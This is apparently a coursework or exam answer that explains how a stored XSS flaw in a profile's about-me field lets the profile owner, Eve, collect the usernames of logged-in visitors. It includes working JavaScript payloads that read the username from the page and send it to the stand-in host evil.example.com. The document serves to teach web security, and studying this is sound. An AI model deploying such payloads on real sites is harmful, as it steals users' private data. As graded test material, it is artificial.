# Question A – Privacy Violation (2 points)

**Goal:**  Show how Eve, who can place arbitrary HTML in the *about‑me* section of her own profile, can learn the usernames of every user who views her profile.

---

### 1.  The vulnerability – stored XSS

* Eve’s *about‑me* field is stored on the server and is rendered **unchanged** when other users view her profile.
* Because the field is not sanitized, Eve can inject a **script element** (or any other executable HTML such as an `onload`‑handler on an `<img>`).
* The injected script runs in the **browser of the visiting user** with the **origin `https://friendly.com`** (same‑origin policy).  Therefore the script has full read‑access to the DOM of the page that shows the visitor’s own username.

---

### 2.  What the page reveals to the visitor

* After a successful login the page shows the logged‑in user’s name in the corner of the UI – e.g. `<span id="username">alice</span>`.
* The logout button points to `https://friendly.com/logout`.  The existence of the button proves that the page is generated after authentication, so the username element is present for every logged‑in visitor.

---

### 3.  Exploitation steps

1. **Inject a payload** into Eve’s profile, for example:
   ```html
   <script>
     // 1️⃣ Locate the element that contains the logged‑in user’s name.
     const nameElem = document.querySelector('#username') ||
                      document.querySelector('.user-name') ||
                      document.querySelector('[data‑username]');
     const username = nameElem ? nameElem.textContent.trim() : '';

     // 2️⃣ Exfiltrate the name to a server controlled by Eve.
     // Using an Image object avoids CORS restrictions because the request is a simple GET.
     if (username) {
       const img = new Image();
       img.src = 'https://evil.example.com/collect?u=' + encodeURIComponent(username);
     }
   </script>
   ```
   *The exact selector (`#username`, `.user-name`, etc.) can be discovered by a quick manual inspection of the page – Eve can test it once with her own account.*

2. **When a logged‑in user (e.g. Bob) visits Eve’s profile**, the browser parses the injected `<script>` and executes it **before the page finishes rendering**.
   * The script reads the text inside the username element – e.g. `Bob`.
   * It creates an `<img>` whose `src` points to Eve’s remote server, embedding the stolen username as a query parameter.
   * The browser automatically issues a GET request to `https://evil.example.com/collect?u=Bob`.  Because the request is a simple image load, the same‑origin policy does not block it, and the response can be an empty 1 × 1 pixel.

3. **Eve’s server logs the request** and therefore obtains the username of every visitor who is logged in while viewing her profile.

---

### 4.  Why the attack works (formal reasoning)

| Premise | Reasoning |
|---------|-----------|
| **P1**: Eve can store arbitrary HTML in the *about‑me* field. | The problem statement explicitly says the field is displayed to other users without sanitisation. |
| **P2**: Scripts executed in the page inherit the page’s origin (`friendly.com`). | Browsers assign the origin of the page to any script element that is part of the document. |
| **P3**: The logged‑in user’s name is present in the DOM (visible in the corner). | Given in the description: after login the username is displayed for the user. |
| **P4**: Same‑origin scripts can read any element of the DOM belonging to that origin. | This follows directly from the same‑origin policy. |
| **P5**: An attacker‑controlled element (e.g., `<img>`) can be used to send a GET request to any domain. | Browsers allow cross‑origin image loads without CORS pre‑flight. |
| **C1** (from P1‑P4): A script injected by Eve can read the username of the visiting user. |
| **C2** (from C1 & P5): The script can exfiltrate the username to Eve’s server. |
| **Conclusion**: Eve can discover the usernames of all users who view her profile. |

---

### 5.  Minimal working payload (single line for brevity)

```html
<script>new Image().src='https://evil.example.com/collect?u='+encodeURIComponent(document.querySelector('#username').innerText);</script>
```

---

### 6.  Counter‑measures (brief, not required for the answer)
* Server‑side HTML sanitisation of the *about‑me* field (e.g., Content‑Security‑Policy, CSP `script-src 'none'`).
* Encode user‑generated content before rendering (HTML‑escape).
* Avoid exposing the username in a predictable DOM element, or at least randomise the element’s identifier per session.

---

**Thus, by exploiting a stored XSS vulnerability, Eve can automatically read the logged‑in visitor’s displayed username from the DOM and send it to a server she controls, thereby violating the privacy of every profile visitor.**